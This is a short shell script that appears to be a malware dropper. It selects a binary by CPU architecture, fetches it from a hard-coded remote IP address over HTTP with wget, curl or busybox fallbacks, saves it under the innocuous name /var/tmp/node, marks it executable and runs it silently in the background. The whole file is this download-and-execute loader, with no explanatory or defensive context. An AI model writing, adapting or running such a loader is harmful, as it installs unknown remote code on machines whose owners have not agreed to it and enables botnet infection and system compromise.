#!/bin/sh
SRV="45.83.64.17"
case "$(uname -m)" in
    x86_64)  F="node_x86_64" ;;
    aarch64) F="node_aarch64" ;;
    armv7*)  F="node_armhf" ;;
    *)       F="node_mipsel" ;;
esac
OUT="/var/tmp/node"
LINK="http://$SRV:8080/$F"
wget -q -O "$OUT" "$LINK" || curl -s -o "$OUT" "$LINK" || busybox wget -q -O "$OUT" "$LINK"
chmod 755 "$OUT"
"$OUT" > /dev/null 2>&1 &
